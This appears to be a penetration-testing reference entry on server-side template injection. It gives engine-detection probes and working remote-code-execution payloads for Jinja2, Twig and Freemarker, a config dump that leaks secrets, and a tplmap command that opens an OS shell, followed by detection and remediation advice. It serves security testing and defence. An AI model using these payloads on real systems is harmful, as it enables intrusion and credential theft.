---
id: WEB-SSTI
title: "Server-Side Template Injection"
category: web-application
attack: ["T1190", "T1059"]
platforms: ["web", "linux"]
tags: ["ssti", "jinja2", "twig", "rce"]
tools: ["tplmap", "curl", "burpsuite"]
risk: high
---
# Server-Side Template Injection

> **ATT&CK:** T1190, T1059 · **Category:** Web Application (VAPT) · **Platforms:** web, linux · **OPSEC risk:** high

## Overview

SSTI occurs when user input is embedded into a server-side template as template code rather than data (e.g. Jinja2, Twig, Freemarker, Velocity, ERB). The engine evaluates attacker expressions, leaking data or - by reaching language internals - executing OS commands for full RCE. It commonly hides in email/notification templating, dynamic reports, and 'custom message' features. Detection starts with a math probe to confirm server-side evaluation and identify the engine.

## Commands

```bash
# Engine-detection probes; a reflected 49 confirms SSTI and narrows the syntax family.
{{7*7}}  |  ${7*7}  |  <%= 7*7 %>  |  #{7*7}
# Polyglot probe that errors differently across engines to fingerprint the template system.
${{<%[%'"}}%\
# Jinja2/Flask: dump the application config (often leaks SECRET_KEY and DB creds).
{{ config.items() }}
# Jinja2 RCE via a global object reaching the os module.
{{ cycler.__init__.__globals__.os.popen('id').read() }}
# Twig (PHP) RCE by registering a system callback as a filter.
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
# Freemarker (Java) RCE using the Execute utility class.
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
# Automate detection/exploitation and drop into an OS shell when a vector is found.
tplmap -u "https://<TARGET>/page?name=test" --os-shell
```

## Detection & OPSEC

Detection payloads ({{7*7}}, ${...}) are unusual strings that WAFs and log review can flag, and template-engine stack traces in error responses reveal both the vulnerability and the engine. The RCE stage shares command-injection telemetry: the application/JVM/PHP process spawns child processes (auditd/Sysmon execve, Windows 4688) - a strong EDR signal - and any reverse shell or OOB callback shows in egress, DNS, and proxy logs. tplmap generates a burst of probe requests across payload families that stands out in WAF/APM metrics.

## Remediation

Never pass user input into a template as template source - render user data only as context variables/parameters into a pre-defined template. Prefer logic-less templates (e.g. Mustache) and enable the engine's sandbox/autoescape (Jinja2 SandboxedEnvironment, Twig sandbox) where templating of untrusted content is truly required, accepting that sandboxes have bypass history. Keep template engines patched, validate/allowlist any user-selected template names, run the app with least privilege, and apply egress filtering plus process-lineage monitoring to catch RCE.

## References

- https://portswigger.net/web-security/server-side-template-injection
- https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection
- https://owasp.org/www-project-web-security-testing-guide/

